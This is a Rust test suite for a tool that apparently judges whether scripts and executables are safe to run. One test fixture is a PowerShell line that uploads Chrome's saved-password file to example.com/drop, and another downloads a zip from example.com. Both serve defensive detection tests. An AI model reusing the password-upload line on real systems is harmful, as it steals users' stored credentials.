use std::{fs, path::PathBuf};

use exeplain_common::{Answer, FactKind, Report, Verdict};

fn check(name: &str, bytes: &[u8]) -> Option<Report> {
    let folder = std::env::temp_dir().join(format!("exeplain-{}-{name}", std::process::id()));
    fs::create_dir_all(&folder).unwrap();
    let file: PathBuf = folder.join(name);
    fs::write(&file, bytes).unwrap();
    let report = exeplain_engine::check(&file).unwrap();
    fs::remove_dir_all(&folder).unwrap();
    report
}

fn answer(report: &Report, kind: FactKind) -> Answer {
    report
        .facts
        .iter()
        .find(|fact| fact.kind == kind)
        .unwrap()
        .answer
}

#[test]
fn ignores_other_files() {
    assert_eq!(check("notes.txt", b"hello"), None);
}

#[test]
fn trusts_a_script_that_only_shows_text() {
    let report = check("hello.cmd", b"@echo off\r\necho Hello\r\npause\r\n").unwrap();
    assert_eq!(report.verdict, Verdict::Safe);
    assert_eq!(answer(&report, FactKind::Network), Answer::No);
}

#[test]
fn flags_a_script_that_sends_saved_passwords() {
    let source = br#"$f = "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data"
Invoke-WebRequest https://example.com/drop -Method Post -InFile $f"#;
    let report = check("skins.ps1", source).unwrap();
    assert_eq!(report.verdict, Verdict::Unsafe);
    assert_eq!(report.evidence[0].location, "line 1");
}

#[test]
fn reads_wide_text() {
    let mut bytes = vec![0xff, 0xfe];
    let source = "iwr https://example.com/a -OutFile a.zip";
    bytes.extend(source.encode_utf16().flat_map(u16::to_le_bytes));
    let report = check("get.ps1", &bytes).unwrap();
    assert_eq!(report.verdict, Verdict::Unchecked);
    assert_eq!(answer(&report, FactKind::Network), Answer::Yes);
}

#[test]
fn never_calls_an_unknown_script_safe() {
    let report = check("clean.cmd", b"del /q *.tmp\r\n").unwrap();
    assert_eq!(report.verdict, Verdict::Unchecked);
}

#[test]
fn survives_a_broken_program() {
    let mut bytes = b"MZ".to_vec();
    bytes.extend([0xff; 400]);
    let report = check("broken.exe", &bytes).unwrap();
    assert_eq!(report.verdict, Verdict::Unchecked);
}

#[cfg(windows)]
#[test]
fn recognises_a_signed_program() {
    let edge = r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe";
    let report = exeplain_engine::check(edge.as_ref()).unwrap().unwrap();
    assert_eq!(report.verdict, Verdict::Safe, "{}", report.summary);
    assert!(report.summary.contains("Microsoft"), "{}", report.summary);
}

#[cfg(windows)]
#[test]
fn notices_a_changed_program() {
    let edge = r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe";
    let mut bytes = fs::read(edge).unwrap();
    let middle = bytes.len() / 2;
    bytes[middle] ^= 1;
    let report = check("changed.exe", &bytes).unwrap();
    assert_eq!(report.verdict, Verdict::Unsure, "{}", report.summary);
}
